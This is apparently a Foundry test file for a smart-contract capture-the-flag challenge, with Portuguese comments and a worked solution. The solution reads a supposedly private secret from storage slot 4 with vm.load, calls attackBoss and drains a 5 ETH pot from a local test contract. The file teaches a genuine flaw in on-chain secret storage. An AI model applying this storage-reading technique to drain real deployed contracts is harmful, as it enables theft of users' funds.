// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../src/CryptoGladiators.sol";

contract GladiatorChallenge is Test {
    CryptoGladiators game;
    address player = makeAddr("player");
    address loserUser = makeAddr("loser");

    function setUp() public {
        // Segredo gerado dinamicamente
        bytes32 secret = keccak256(abi.encodePacked("UpperCut", block.timestamp));
        
        // 1. Deploy do jogo
        game = new CryptoGladiators(secret);

        // 2. Simulação de "Realismo":
        // Um usuário comum tenta jogar, erra o segredo e perde dinheiro.
        // Isso aumenta o prêmio ("Pote") do jogo.
        vm.deal(loserUser, 10 ether);
        vm.startPrank(loserUser);
        // O perdedor tenta 5 vezes e erra todas
        for(uint i=0; i<5; i++) {
            // Avança o tempo para passar o cooldown
            vm.warp(block.timestamp + 2 minutes);
            game.attackBoss{value: 1 ether}(bytes32("WrongGuess"));
        }
        vm.stopPrank();

        // O contrato agora tem 5 ETH de saldo dos perdedores.
        assertEq(address(game).balance, 5 ether);

        // 3. Preparar o Jogador (Hacker)
        // Damos 1.1 ETH. 1 ETH para a taxa, 0.1 para o gás.
        vm.deal(player, 1.1 ether);
    }

    function testExploit() public {
        vm.startPrank(player);

        // ----------------------------------------------------
        // OBJETIVO: Recuperar todo o saldo do contrato (5 ETH + sua aposta).
        // CUSTO: Você precisa pagar 1 ETH para jogar.
        // RISCO: Se errar, perde seu 1 ETH.
        //
        // MAPA DO STORAGE:
        // Slot 0: owner, paused
        // Slot 1: treasury
        // Slot 2: entryFee
        // Slot 3: bossHp
        // Slot 4: _bossSecretWeakness <--- ALVO
        // ----------------------------------------------------

        // ESCREVA SEU EXPLOIT AQUI:

        // 1. Leia o slot correto
        // bytes32 secret = ...

        // 2. Chame a função pagando a taxa
        // game.attackBoss{value: 1 ether}(secret);

        // ----------------------------------------------------
        bytes32 secret = vm.load(address(game), bytes32(uint256(4)));
        game.attackBoss{value: 1 ether}(secret);
        
        vm.stopPrank();
    }

    modifier checkSuccess() {
        _;
        // O jogador deve ter seu 1.1 ETH inicial + os 5 ETH do pote
        // Nota: Como ele paga 1 ETH e recebe de volta (1 + 5), o saldo final deve ser ~6.1 ETH
        assertEq(player.balance, 6.1 ether, "Did not allow funds");
        assertEq(address(game).balance, 0, "Pot not drained");
    }

    function testSolution() public checkSuccess {
        testExploit();
    }
}